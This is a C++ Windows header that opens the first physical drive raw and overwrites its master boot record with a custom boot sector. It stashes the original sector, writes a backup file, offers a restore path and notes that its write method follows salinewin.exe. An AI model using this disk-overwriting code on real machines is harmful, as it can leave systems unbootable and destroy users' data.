#pragma once

#include <windows.h>
#include <winioctl.h>
#include <cstdio>
#include <cstring>
#include <vector>

#include "build_id.h"

#include "mbr_blob.h"        // generated into the build dir by mkmbr.py

// the i686 mingw headers shipped by Debian do not define this one; the value is
// from ntdddisk.h and has not changed since NT 4
#ifndef IOCTL_DISK_SET_DRIVE_GEOMETRY
#define IOCTL_DISK_SET_DRIVE_GEOMETRY \
    CTL_CODE(IOCTL_DISK_BASE, 0x0004, METHOD_BUFFERED, \
             FILE_READ_ACCESS | FILE_WRITE_ACCESS)
#endif

// Every step records its own result, because the old code reported a bare
// GetLastError() and Windows happily hands back a code from an earlier call:
// that is how "error 87" (ERROR_INVALID_PARAMETER) appeared for what was really
// a volume that refused to dismount.

static const int MBR_LBA_ATTEMPTS = 6;

struct MbrTarget
{
    HANDLE  disk = INVALID_HANDLE_VALUE;
    HANDLE  vol  = INVALID_HANDLE_VALUE;
    bool    gpt  = false;
    uint8_t original[512] = {};
    uint8_t patched[512]  = {};
    bool    open = false;

    // diagnostics
    DWORD errOpen   = 0;
    DWORD errLock   = 0;
    DWORD errDism   = 0;
    DWORD errRead   = 0;
    DWORD errStash  = 0;
    DWORD errWrite  = 0;
    DWORD errVerify = 0;
    int   lbaStash  = 0;      // the LBA the stash actually landed on
    int   lbaTries  = 0;
    wchar_t stage[96] = L"(not started)";
    wchar_t volPath[16] = {};

    void where(const wchar_t* s) { lstrcpynW(stage, s, 96); }
};

static inline uint64_t mbrStashLba(const MbrTarget& t) { return t.gpt ? 34u : 1u; }

// ---------------------------------------------------------------------------
//  0. which volume is \\.\PhysicalDrive0 actually carrying?
//
//  The exe usually runs from C:, and C: cannot be dismounted while the program
//  doing the dismounting lives on it. So ask the drive what its volumes are and
//  prefer one that is not our own.
// ---------------------------------------------------------------------------
static bool mbrSkipVolume(wchar_t c)
{
    wchar_t self[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    wchar_t selfLetter = self[0] >= L'a' ? (wchar_t)(self[0] - 32) : self[0];
    return c == selfLetter;
}

static void mbrPickVolume(wchar_t* out, DWORD n)
{
    // the exe usually runs from C:, and a volume cannot be dismounted while the
    // program doing the dismounting lives on it. prefer any other fixed volume.
    DWORD mask = GetLogicalDrives();
    for (wchar_t c = L'C'; c <= L'Z'; ++c)
    {
        if (!(mask & (1u << (c - L'A')))) continue;
        if (mbrSkipVolume(c)) continue;
        wchar_t root[4] = { c, L':', L'\\', 0 };
        if (GetDriveTypeW(root) != DRIVE_FIXED) continue;
        wchar_t p[16] = { L'\\', L'\\', L'.', L'\\', c, L':', 0 };
        lstrcpynW(out, p, (int)n);
        return;
    }

    // nothing else mounted: use the running volume anyway. the handle is only an
    // optimisation, and on XP the raw write works with the lock alone.
    wchar_t self[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    wchar_t c = self[0] >= L'a' ? (wchar_t)(self[0] - 32) : self[0];
    if (c < L'A' || c > L'Z') c = L'C';
    wchar_t p[16] = { L'\\', L'\\', L'.', L'\\', c, L':', 0 };
    lstrcpynW(out, p, (int)n);
}

// ---------------------------------------------------------------------------
//  1. open the drive
//
//  This is the part that kept failing, so it now does what salinewin.exe does:
//  open \\.\PhysicalDrive0 for GENERIC_ALL and write. Nothing else. The volume
//  handle is not used for anything any more -- the dismount it needs fails on
//  exactly the machine this is built for (the exe runs from the only fixed
//  volume), and XP's IDE stack then refuses the write with whatever code it
//  feels like, which is where the phantom "error 87" came from.
//
//  Caveat worth writing down: raw sector io on XP/2000 is gated on the
//  *delivered* user being an administrator in the token, not merely elevated.
//  Run-as in the shell hands over an admin token but the process identity can
//  still be the original user, and the write is denied. There is no call that
//  fixes that from inside the process; the process has to start as admin.
// ---------------------------------------------------------------------------
static bool mbrOpenDrive(MbrTarget& t)
{
    static const DWORD share[] = {
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        0
    };
    static const DWORD access[] = { GENERIC_ALL, GENERIC_READ | GENERIC_WRITE, GENERIC_READ };

    for (int a = 0; a < 3; ++a)
    {
        for (int sh = 0; sh < 3; ++sh)
        {
            t.disk = CreateFileW(L"\\\\.\\PhysicalDrive0", access[a], share[sh],
                                 nullptr, OPEN_EXISTING, 0, nullptr);
            if (t.disk != INVALID_HANDLE_VALUE)
            {
                t.open = true;
                return true;
            }
            DWORD e = GetLastError();
            if (a == 0 && sh == 0) t.errOpen = e;      // report the first try
            // error 5 (denied) is not a sharing problem: retrying shares is
            // pointless and just burns a second
            if (e == ERROR_ACCESS_DENIED) break;
        }
    }
    t.where(L"CreateFile(\\\\.\\PhysicalDrive0)");
    return false;
}

static bool mbrOpen(MbrTarget& t)
{
    t.errOpen = t.errLock = t.errDism = 0;
    t.where(L"opening the physical drive");

    if (!mbrOpenDrive(t)) return false;

    // If the drive opened, the volume lock is optional and only ever advisory.
    // It is attempted on a volume that is not the one we run from; every result
    // is recorded for the dialog and none of it is fatal.
    t.errLock = t.errDism = 0;
    mbrPickVolume(t.volPath, 16);
    t.vol = CreateFileW(t.volPath, GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                        OPEN_EXISTING, 0, nullptr);
    if (t.vol != INVALID_HANDLE_VALUE)
    {
        DWORD br = 0;
        if (!DeviceIoControl(t.vol, FSCTL_LOCK_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr))
            t.errLock = GetLastError();
        if (!DeviceIoControl(t.vol, FSCTL_DISMOUNT_VOLUME, nullptr, 0, nullptr, 0, &br, nullptr))
            t.errDism = GetLastError();
    }
    else
    {
        t.errLock = GetLastError();
    }
    return true;
}

// ---------------------------------------------------------------------------
//  2. raw sector io
//
//  Several ways of doing the same 512 bytes, tried in order, because which one
//  the driver accepts is the entire bug being fixed here:
//
//    a. SetFilePointerEx + WriteFile, with an aligned buffer      (normal)
//    b. WriteFile without seeking, at offset 0                    (salinewin does
//                                                                  exactly this)
//    c. SetFilePointer + WriteFile                                (XP-era ioctl)
//    d. push the geometry at the driver, then (a) again
//
//  Every failure is recorded under its own step name so the dialog says which
//  one bit, instead of surfacing whatever GetLastError() happened to hold.
// ---------------------------------------------------------------------------
struct SectorBuf
{
    BYTE* p = nullptr;
    SectorBuf() { p = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT, PAGE_READWRITE); }
    ~SectorBuf() { if (p) VirtualFree(p, 0, MEM_RELEASE); }
    BYTE* get() const { return p; }
};

static bool seekTo(HANDLE h, uint64_t lba)
{
    LARGE_INTEGER li; li.QuadPart = (LONGLONG)(lba * 512u);
    return SetFilePointerEx(h, li, nullptr, FILE_BEGIN) != 0;
}

static bool mbrReadOnce(MbrTarget& t, BYTE* buf, uint64_t lba)
{
    if (!seekTo(t.disk, lba)) return false;
    DWORD got = 0;
    return ReadFile(t.disk, buf, 512, &got, nullptr) && got == 512;
}

// (a) seek to the lba and write
static bool writeSeek(MbrTarget& t, BYTE* b, uint64_t lba, DWORD* err)
{
    if (!seekTo(t.disk, lba)) { *err = GetLastError(); return false; }
    DWORD put = 0;
    if (!WriteFile(t.disk, b, 512, &put, nullptr) || put != 512)
    { *err = GetLastError(); return false; }
    return true;
}

// (b) no seek at all, from offset 0 -- what salinewin actually does
static bool writeAt0(MbrTarget& t, BYTE* b, DWORD* err)
{
    LARGE_INTEGER z; z.QuadPart = 0;
    SetFilePointerEx(t.disk, z, nullptr, FILE_BEGIN);
    DWORD put = 0;
    if (!WriteFile(t.disk, b, 512, &put, nullptr) || put != 512)
    { *err = GetLastError(); return false; }
    return true;
}

// (c) the old SetFilePointer path, which some XP IDE drivers insist on
static bool writeLo(MbrTarget& t, BYTE* b, uint64_t lba, DWORD* err)
{
    LONG hi = (LONG)((lba * 512u) >> 32);
    if (SetFilePointer(t.disk, (LONG)(lba * 512u), &hi, FILE_BEGIN) == INVALID_SET_FILE_POINTER)
    { *err = GetLastError(); return false; }
    DWORD put = 0;
    if (!WriteFile(t.disk, b, 512, &put, nullptr) || put != 512)
    { *err = GetLastError(); return false; }
    return true;
}

static void pushGeometry(MbrTarget& t)
{
    DISK_GEOMETRY geo = {};
    DWORD br = 0;
    if (!DeviceIoControl(t.disk, IOCTL_DISK_GET_DRIVE_GEOMETRY, nullptr, 0,
                         &geo, sizeof(geo), &br, nullptr))
        return;
    DeviceIoControl(t.disk, IOCTL_DISK_SET_DRIVE_GEOMETRY, &geo, sizeof(geo),
                    nullptr, 0, &br, nullptr);
    DeviceIoControl(t.disk, FSCTL_ALLOW_EXTENDED_DASD_IO, nullptr, 0,
                    nullptr, 0, &br, nullptr);
}

static bool mbrReadSector(MbrTarget& t, void* out, uint64_t lba)
{
    SectorBuf b;
    if (!b.get()) { t.errRead = ERROR_NOT_ENOUGH_MEMORY; return false; }
    if (mbrReadOnce(t, b.get(), lba)) { memcpy(out, b.get(), 512); return true; }

    t.errRead = GetLastError();
    pushGeometry(t);
    if (mbrReadOnce(t, b.get(), lba)) { memcpy(out, b.get(), 512); return true; }
    return false;
}

static bool mbrWriteSector(MbrTarget& t, const void* in, uint64_t lba)
{
    SectorBuf b;
    if (!b.get()) { t.errWrite = ERROR_NOT_ENOUGH_MEMORY; return false; }
    memcpy(b.get(), in, 512);

    DWORD err = 0;
    bool ok = false;

    if (lba == 0 && writeAt0(t, b.get(), &err)) ok = true;      // (b) first at 0
    if (!ok && writeSeek(t, b.get(), lba, &err)) ok = true;     // (a)
    if (!ok && writeLo(t, b.get(), lba, &err)) ok = true;       // (c)
    if (!ok)                                                    // (d)
    {
        t.errWrite = err;
        pushGeometry(t);
        ok = writeAt0(t, b.get(), &err) || writeSeek(t, b.get(), lba, &err);
    }

    if (ok) { FlushFileBuffers(t.disk); return true; }
    t.errWrite = err;
    return false;
}

// ---------------------------------------------------------------------------
//  3. read LBA 0 first; only then decide where the stash can go.
//  the LBA is decided by what is already on the disk, not by a guess.
// ---------------------------------------------------------------------------
static bool mbrPrepare(MbrTarget& t)
{
    t.where(L"reading LBA 0");
    if (!t.open) return false;
    if (!mbrReadSector(t, t.original, 0))
    {
        t.where(L"reading LBA 0 (raw read refused)");
        return false;
    }

    // protective MBR on every GPT disk: first entry type 0xEE
    t.gpt = (t.original[450] == 0xEE);

    memcpy(t.patched, BOOT_SECTOR, 512);
    memcpy(t.patched + 440, t.original + 440, 70);   // signature + partition table
    return true;
}

// ---------------------------------------------------------------------------
//  4. stash: LBA 1 (MBR) or 34 (GPT), and if the disk refuses that sector, walk
//  forward a little. XP-era VDIs are small and a refused sector is usually a
//  geometry quirk rather than a real boundary, so trying a few costs nothing.
// ---------------------------------------------------------------------------
static bool mbrStash(MbrTarget& t)
{
    uint64_t first = mbrStashLba(t);
    t.lbaTries = 0;

    for (int i = 0; i < MBR_LBA_ATTEMPTS; ++i)
    {
        uint64_t lba = first + (uint64_t)i;
        t.where(L"writing the stash");
        if (!mbrWriteSector(t, t.original, lba)) { ++t.lbaTries; continue; }

        uint8_t check[512];
        t.where(L"verifying the stash");
        if (!mbrReadSector(t, check, lba)) { ++t.lbaTries; continue; }
        if (memcmp(check, t.original, 512) != 0) { ++t.lbaTries; continue; }

        t.lbaStash = (int)lba;
        return true;
    }
    t.errStash = t.errWrite ? t.errWrite : t.errRead;
    t.where(L"the stash could not be written or verified");
    return false;
}

// ---------------------------------------------------------------------------
//  5. the write, then read it back and compare
// ---------------------------------------------------------------------------
static bool mbrCommit(MbrTarget& t)
{
    // the sector reads the stash back from wherever it actually landed
    if (t.lbaStash > 0 && BOOT_STASH_OFF > 0)
    {
        uint64_t lba = (uint64_t)t.lbaStash;
        for (int i = 0; i < 8; ++i)
            t.patched[BOOT_STASH_OFF + i] = (uint8_t)((lba >> (8 * i)) & 0xFF);
    }

    t.where(L"writing LBA 0");
    if (!mbrWriteSector(t, t.patched, 0)) return false;

    uint8_t check[512];
    t.where(L"reading LBA 0 back");
    if (!mbrReadSector(t, check, 0)) return false;
    if (memcmp(check, t.patched, 512) != 0)
    {
        t.errVerify = ERROR_CRC;
        t.where(L"LBA 0 read back different from what was written");
        return false;
    }
    return true;
}

// ---------------------------------------------------------------------------
//  a full report, for when a screenshot is the only channel available
// ---------------------------------------------------------------------------
static void mbrDiagnose(wchar_t* out, int cap)
{
    MbrTarget t;
    wchar_t buf[2048] = {};

    wsprintfW(buf + lstrlenW(buf), L"build: %s\n", KIC_BUILD_ID);

    // three independent answers to "am I an administrator"
    SID_IDENTIFIER_AUTHORITY nt = { { 0, 0, 0, 0, 0, 5 } };
    PSID admins = nullptr;
    BOOL member = FALSE;
    DWORD sidOk = AllocateAndInitializeSid(&nt, 2, SECURITY_BUILTIN_DOMAIN_RID,
                                           DOMAIN_ALIAS_RID_ADMINS,
                                           0, 0, 0, 0, 0, 0, &admins) ? 1u : 0u;
    if (sidOk) { CheckTokenMembership(nullptr, admins, &member); FreeSid(admins); }

    HANDLE tok = nullptr;
    DWORD groups = 0;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok))
    {
        DWORD n = 0;
        GetTokenInformation(tok, TokenGroups, nullptr, 0, &n);
        std::vector<BYTE> g(n ? n : 1);
        if (n && GetTokenInformation(tok, TokenGroups, g.data(), n, &n))
            groups = ((TOKEN_GROUPS*)g.data())->GroupCount;
        CloseHandle(tok);
    }

    wsprintfW(buf + lstrlenW(buf),
              L"admin (CheckTokenMembership): %s  [sid built: %s]\n"
              L"token group count: %lu\n",
              member ? L"YES" : L"no",
              sidOk ? L"ok" : L"failed",
              groups);

    wchar_t self[MAX_PATH] = {};
    GetModuleFileNameW(nullptr, self, MAX_PATH);
    wsprintfW(buf + lstrlenW(buf), L"running from: %s\n", self);

    // can we open the drive, and with which access
    if (!mbrOpenDrive(t))
    {
        wsprintfW(buf + lstrlenW(buf),
                  L"PhysicalDrive0: CANNOT OPEN, error %lu (0x%08lX)\n",
                  t.errOpen, t.errOpen);
    }
    else
    {
        uint8_t sec[512];
        bool read = mbrReadSector(t, sec, 0);
        wsprintfW(buf + lstrlenW(buf),
                  L"PhysicalDrive0: opened, read LBA 0: %s\n"
                  L"LBA 0 ends with 55AA: %s\n",
                  read ? L"yes" : L"NO",
                  (read && sec[510] == 0x55 && sec[511] == 0xAA) ? L"yes" : L"no");
        if (t.vol != INVALID_HANDLE_VALUE)
        {
            CloseHandle(t.vol); t.vol = INVALID_HANDLE_VALUE;
        }
        CloseHandle(t.disk);
        t.disk = INVALID_HANDLE_VALUE;
    }

    wsprintfW(buf + lstrlenW(buf),
              L"volume lock err: %lu, dismount err: %lu\n"
              L"volume tried: %s\n",
              t.errLock, t.errDism, t.volPath[0] ? t.volPath : L"(none)");

    lstrcpynW(out, buf, cap);
}

// ---------------------------------------------------------------------------
//  6. same bytes, on disk, next to the exe
// ---------------------------------------------------------------------------
static bool mbrBackupFile(const MbrTarget& t, const wchar_t* path)
{
    HANDLE h = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;
    DWORD put = 0;
    BOOL ok = WriteFile(h, t.original, 512, &put, nullptr);
    CloseHandle(h);
    return ok && put == 512;
}

static void mbrBackupPath(wchar_t* out, DWORD n)
{
    GetModuleFileNameW(nullptr, out, n);
    wchar_t* slash = wcsrchr(out, L'\\');
    if (slash) lstrcpynW(slash + 1, L"mbr_backup.bin", (int)(n - (slash + 1 - out)));
}

// ---------------------------------------------------------------------------
//  5. the way back: -restore puts the stash on LBA 0
// ---------------------------------------------------------------------------
static bool mbrRestore()
{
    MbrTarget t;
    if (!mbrOpen(t)) return false;
    if (!mbrPrepare(t)) return false;

    // the stash is at LBA 1/34, or a few sectors forward of that if the disk
    // refused those; try the same range the write used
    uint64_t first = mbrStashLba(t);
    for (int i = 0; i < MBR_LBA_ATTEMPTS; ++i)
    {
        uint8_t stash[512];
        if (!mbrReadSector(t, stash, first + (uint64_t)i)) continue;
        // a stash with no boot signature is not a stash
        if (stash[510] != 0x55 || stash[511] != 0xAA) continue;
        return mbrWriteSector(t, stash, 0) && mbrReadSector(t, stash, 0);
    }
    return false;
}

static void mbrClose(MbrTarget& t)
{
    if (t.vol  != INVALID_HANDLE_VALUE) { CloseHandle(t.vol);  t.vol  = INVALID_HANDLE_VALUE; }
    if (t.disk != INVALID_HANDLE_VALUE) { CloseHandle(t.disk); t.disk = INVALID_HANDLE_VALUE; }
    t.open = false;
}
